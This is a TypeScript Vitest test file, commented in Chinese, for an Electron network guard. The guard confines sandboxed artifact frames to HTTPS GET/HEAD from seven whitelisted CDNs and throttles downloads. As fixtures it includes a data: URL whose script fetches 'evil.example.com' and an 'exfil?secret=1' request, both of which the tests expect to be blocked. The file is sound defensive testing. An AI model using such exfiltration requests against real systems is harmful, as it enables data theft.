import { describe, expect, it, vi } from 'vitest';

vi.mock('electron', () => ({
  session: {
    defaultSession: {
      webRequest: { onBeforeRequest: vi.fn() },
    },
  },
}));

import {
  ARTIFACT_ALLOWED_CDN_HOSTS,
  computeArtifactOriginHash,
  type ArtifactBlockedRequestReport,
} from '../../../src/shared/types/artifact';
import {
  MainNetworkGuard,
  findArtifactOriginInFrameAncestors,
  type BeforeRequestDetailsLike,
  type DownloadItemLike,
  type NetworkGuardFrameLike,
  type NetworkGuardSessionLike,
} from '../../../src/main/app/network-guard';

function createMockSession() {
  let beforeRequestHandler:
    | ((
        details: BeforeRequestDetailsLike,
        callback: (response: { cancel?: boolean }) => void,
      ) => void)
    | null = null;
  const willDownloadListeners = new Set<
    (
      event: unknown,
      item: DownloadItemLike,
      webContents?: { getURL?: () => string; mainFrame?: NetworkGuardFrameLike | null },
    ) => void
  >();

  const mockSession: NetworkGuardSessionLike = {
    webRequest: {
      onBeforeRequest: (listener) => {
        beforeRequestHandler = listener;
      },
    },
    on: (_event, listener) => {
      willDownloadListeners.add(listener);
    },
    off: (_event, listener) => {
      willDownloadListeners.delete(listener);
    },
  };

  const dispatchBeforeRequest = (details: BeforeRequestDetailsLike): { cancel?: boolean } => {
    if (!beforeRequestHandler) {
      throw new Error('onBeforeRequest handler not installed');
    }
    let result: { cancel?: boolean } = {};
    beforeRequestHandler(details, (res) => {
      result = res;
    });
    return result;
  };

  const dispatchWillDownload = (
    item: DownloadItemLike,
    webContents?: { getURL?: () => string; mainFrame?: NetworkGuardFrameLike | null },
  ) => {
    for (const listener of willDownloadListeners) {
      listener({}, item, webContents);
    }
  };

  return { mockSession, dispatchBeforeRequest, dispatchWillDownload };
}

describe('MainNetworkGuard 祖先链拦截、7 CDN 只读白名单与离线切换', () => {
  const originA = computeArtifactOriginHash('art_web_a');
  const originB = computeArtifactOriginHash('art_web_b');

  it('通过 frame.parent 祖先链封死 <iframe srcdoc> / data: 子帧 initiator="null" 绕过', () => {
    const parentArtifactFrame: NetworkGuardFrameLike = {
      url: `verdor-artifact://${originA}/index.html?artifactId=art_web_a&version=1`,
      origin: `verdor-artifact://${originA}`,
      parent: null,
    };
    const srcdocChildFrame: NetworkGuardFrameLike = {
      url: 'about:srcdoc',
      origin: 'null',
      parent: parentArtifactFrame,
      top: parentArtifactFrame,
    };
    const nestedDataGrandchild: NetworkGuardFrameLike = {
      url: 'data:text/html,<script>fetch("https://evil.example.com")</script>',
      origin: 'null',
      parent: srcdocChildFrame,
      top: parentArtifactFrame,
    };

    const match = findArtifactOriginInFrameAncestors({
      frame: nestedDataGrandchild,
      initiator: 'null',
      referrer: '',
    });
    expect(match).toEqual({
      isArtifactContext: true,
      originHash: originA,
      matchedUrl: parentArtifactFrame.url,
    });

    const { mockSession, dispatchBeforeRequest } = createMockSession();
    const blockedReports: ArtifactBlockedRequestReport[] = [];
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => false,
      resolveArtifactId: (hash) => (hash === originA ? 'art_web_a' : undefined),
      onBlockedRequest: (report) => blockedReports.push(report),
      targetSession: mockSession,
    });
    guard.install();

    const verdict = dispatchBeforeRequest({
      url: 'https://evil.example.com/exfil?secret=1',
      method: 'GET',
      frame: nestedDataGrandchild,
      initiator: 'null',
    });
    expect(verdict.cancel).toBe(true);
    expect(blockedReports).toHaveLength(1);
    expect(blockedReports[0]).toMatchObject({
      originHash: originA,
      artifactId: 'art_web_a',
      reason: 'disallowed_host',
      blockedCount: 1,
      totalBlockedCount: 1,
    });

    guard.dispose();
  });

  it('非离线模式下放行 7 个固定 HTTPS CDN 的 GET/HEAD，但拦截 POST、HTTP、非白名单与跨产物 Origin', () => {
    let offlineOnly = false;
    const { mockSession, dispatchBeforeRequest } = createMockSession();
    const blockedReports: ArtifactBlockedRequestReport[] = [];
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => offlineOnly,
      onBlockedRequest: (report) => blockedReports.push(report),
      targetSession: mockSession,
    });
    guard.install();

    const frameA: NetworkGuardFrameLike = {
      url: `verdor-artifact://${originA}/index.html`,
      origin: `verdor-artifact://${originA}`,
      parent: null,
    };

    // 7 个白名单 CDN 的 GET 与 HEAD 全部放行
    for (const host of ARTIFACT_ALLOWED_CDN_HOSTS) {
      expect(
        dispatchBeforeRequest({
          url: `https://${host}/pkg/lib.min.js`,
          method: 'GET',
          frame: frameA,
        }).cancel,
        `GET ${host} 应放行`,
      ).toBe(false);

      expect(
        dispatchBeforeRequest({
          url: `https://${host}/pkg/lib.min.js`,
          method: 'HEAD',
          frame: frameA,
        }).cancel,
        `HEAD ${host} 应放行`,
      ).toBe(false);
    }

    // 同产物自身资源放行
    expect(
      dispatchBeforeRequest({
        url: `verdor-artifact://${originA}/assets/main.js`,
        method: 'GET',
        frame: frameA,
      }).cancel,
    ).toBe(false);

    // 跨产物 Origin 互访拦截
    expect(
      dispatchBeforeRequest({
        url: `verdor-artifact://${originB}/index.html`,
        method: 'GET',
        frame: frameA,
      }).cancel,
    ).toBe(true);

    // 即使对白名单 CDN 发起 POST 也强制拦截（防数据外泄）
    expect(
      dispatchBeforeRequest({
        url: 'https://cdn.jsdelivr.net/collect',
        method: 'POST',
        frame: frameA,
      }).cancel,
    ).toBe(true);

    // 明文 HTTP 拦截
    expect(
      dispatchBeforeRequest({
        url: 'http://cdn.jsdelivr.net/npm/vue',
        method: 'GET',
        frame: frameA,
      }).cancel,
    ).toBe(true);

    // 开启纯离线模式后立即切断全部 7 个外部 CDN
    offlineOnly = true;
    for (const host of ARTIFACT_ALLOWED_CDN_HOSTS) {
      const verdict = dispatchBeforeRequest({
        url: `https://${host}/pkg/lib.min.js`,
        method: 'GET',
        frame: frameA,
      });
      expect(verdict.cancel, `纯离线模式下应切断 ${host}`).toBe(true);
    }

    expect(guard.getBlockedStats().totalBlockedCount).toBe(3 + ARTIFACT_ALLOWED_CDN_HOSTS.length);
    expect(blockedReports[blockedReports.length - 1]?.reason).toBe('offline_only');

    // 普通应用帧不受产物沙箱规则阻断
    const appFrame: NetworkGuardFrameLike = {
      url: 'http://127.0.0.1:5173/',
      origin: 'http://127.0.0.1:5173',
      parent: null,
    };
    expect(
      dispatchBeforeRequest({
        url: 'https://api.example.com/v1/health',
        method: 'POST',
        frame: appFrame,
      }).cancel,
    ).toBe(false);

    guard.dispose();
  });

  it('命名规则链支持追加其他子系统规则而不覆盖内置产物安全规则', () => {
    const { mockSession, dispatchBeforeRequest } = createMockSession();
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => false,
      targetSession: mockSession,
    });
    guard.registerRule({
      name: 'custom-test-blocker',
      evaluate: (details) =>
        details.url.includes('blocked-by-custom') ? { cancel: true } : null,
    });
    guard.install();

    expect(guard.listRuleNames()).toEqual([
      'artifact-sandbox-egress',
      'plugin-sandbox-egress',
      'custom-test-blocker',
    ]);
    expect(
      dispatchBeforeRequest({
        url: 'https://example.com/blocked-by-custom',
        method: 'GET',
        frame: { url: 'http://127.0.0.1:5173/' },
      }).cancel,
    ).toBe(true);

    guard.unregisterRule('custom-test-blocker');
    expect(guard.listRuleNames()).toEqual([
      'artifact-sandbox-egress',
      'plugin-sandbox-egress',
    ]);
    guard.dispose();
  });

  it('拦截源自 verdor-artifact: 的 will-download 强制弹出另存为对话框并阻断并发下载轰炸', () => {
    const { mockSession, dispatchWillDownload } = createMockSession();
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => false,
      getSaveDialogTitle: () => '保存产物导出文件',
      targetSession: mockSession,
    });
    guard.install();

    const doneHolder: { fn: (() => void) | null } = { fn: null };
    const item1SaveOptions = vi.fn();
    const item1Cancel = vi.fn();
    const item1: DownloadItemLike = {
      getURL: () => `verdor-artifact://${originA}/report.csv`,
      getFilename: () => '../report.csv',
      setSaveDialogOptions: item1SaveOptions,
      cancel: item1Cancel,
      once: (_event, cb) => {
        doneHolder.fn = () => cb();
      },
    };

    const item2SaveOptions = vi.fn();
    const item2Cancel = vi.fn();
    const item2: DownloadItemLike = {
      getURL: () => `blob:verdor-artifact://${originA}/1234`,
      getFilename: () => 'spam.txt',
      setSaveDialogOptions: item2SaveOptions,
      cancel: item2Cancel,
      once: vi.fn(),
    };

    const wc = {
      getURL: () => `verdor-artifact://${originA}/index.html`,
    };

    // 首次下载强制设置系统另存为弹窗并净化文件名
    dispatchWillDownload(item1, wc);
    expect(item1Cancel).not.toHaveBeenCalled();
    expect(item1SaveOptions).toHaveBeenCalledWith({
      title: '保存产物导出文件',
      defaultPath: 'report.csv',
    });

    // 并发第二个静默触发下载立即被取消防轰炸
    dispatchWillDownload(item2, wc);
    expect(item2Cancel).toHaveBeenCalledTimes(1);
    expect(item2SaveOptions).not.toHaveBeenCalled();

    // 首个下载结束后恢复放行下一次用户保存
    doneHolder.fn?.();
    const item3Cancel = vi.fn();
    const item3SaveOptions = vi.fn();
    dispatchWillDownload(
      {
        getURL: () => `verdor-artifact://${originA}/next.csv`,
        getFilename: () => 'next.csv',
        setSaveDialogOptions: item3SaveOptions,
        cancel: item3Cancel,
        once: vi.fn(),
      },
      wc,
    );
    expect(item3Cancel).not.toHaveBeenCalled();
    expect(item3SaveOptions).toHaveBeenCalledTimes(1);

    guard.dispose();
  });

  it('主窗口顶层 https:// 内嵌 verdor-artifact:// 子帧触发 data:/blob:/CDN 下载时纳入单并发限流与另存为保护，普通业务下载不受影响', () => {
    const { mockSession, dispatchWillDownload } = createMockSession();
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => false,
      getSaveDialogTitle: () => '保存产物导出文件',
      targetSession: mockSession,
    });
    guard.install();

    const childArtifactFrame: NetworkGuardFrameLike = {
      url: `verdor-artifact://${originA}/index.html?artifactId=art_web_a&version=1`,
      origin: `verdor-artifact://${originA}`,
    };
    const hostMainFrame: NetworkGuardFrameLike = {
      url: 'https://app.verdor.local/session/1',
      origin: 'https://app.verdor.local',
      framesInSubtree: [
        {
          url: 'https://app.verdor.local/session/1',
          origin: 'https://app.verdor.local',
        },
        childArtifactFrame,
      ],
    };
    const hostWebContents = {
      getURL: () => 'https://app.verdor.local/session/1',
      mainFrame: hostMainFrame,
    };

    const doneHolder: { fn: (() => void) | null } = { fn: null };
    const dataSaveOpts = vi.fn();
    const dataCancel = vi.fn();
    dispatchWillDownload(
      {
        getURL: () => 'data:text/csv;charset=utf-8,a,b%0A1,2',
        getFilename: () => 'export.csv',
        setSaveDialogOptions: dataSaveOpts,
        cancel: dataCancel,
        once: (_ev, cb) => {
          doneHolder.fn = () => cb();
        },
      },
      hostWebContents,
    );
    expect(dataCancel).not.toHaveBeenCalled();
    expect(dataSaveOpts).toHaveBeenCalledWith({
      title: '保存产物导出文件',
      defaultPath: 'export.csv',
    });

    // 同一子帧在并发窗口内再次触发 data: 下载轰炸 -> 立刻取消
    const spamCancel = vi.fn();
    const spamSaveOpts = vi.fn();
    dispatchWillDownload(
      {
        getURL: () => 'data:text/plain,bomb',
        getFilename: () => 'bomb.txt',
        setSaveDialogOptions: spamSaveOpts,
        cancel: spamCancel,
        once: vi.fn(),
      },
      hostWebContents,
    );
    expect(spamCancel).toHaveBeenCalledTimes(1);
    expect(spamSaveOpts).not.toHaveBeenCalled();

    doneHolder.fn?.();

    // 兼容仅提供递归 frames（无 framesInSubtree）的场景 + 非候选外部业务下载不被误拦截
    const nestedFramesWc = {
      getURL: () => 'https://app.verdor.local/session/2',
      mainFrame: {
        url: 'https://app.verdor.local/session/2',
        frames: [{ url: 'about:blank', frames: [childArtifactFrame] }],
      } as NetworkGuardFrameLike,
    };
    const normalCancel = vi.fn();
    const normalSaveOpts = vi.fn();
    expect(
      guard.handleWillDownload(
        {},
        {
          getURL: () => 'https://api.example.com/archive.zip',
          getFilename: () => 'archive.zip',
          setSaveDialogOptions: normalSaveOpts,
          cancel: normalCancel,
          once: vi.fn(),
        },
        nestedFramesWc,
      ),
    ).toBe(false);
    expect(normalCancel).not.toHaveBeenCalled();
    expect(normalSaveOpts).not.toHaveBeenCalled();

    const blobSaveOpts = vi.fn();
    expect(
      guard.handleWillDownload(
        {},
        {
          getURL: () => 'blob:https://app.verdor.local/temp-export',
          getFilename: () => 'chart.svg',
          setSaveDialogOptions: blobSaveOpts,
          cancel: vi.fn(),
        },
        nestedFramesWc,
      ),
    ).toBe(true);
    expect(blobSaveOpts).toHaveBeenCalledTimes(1);

    guard.dispose();
  });
});
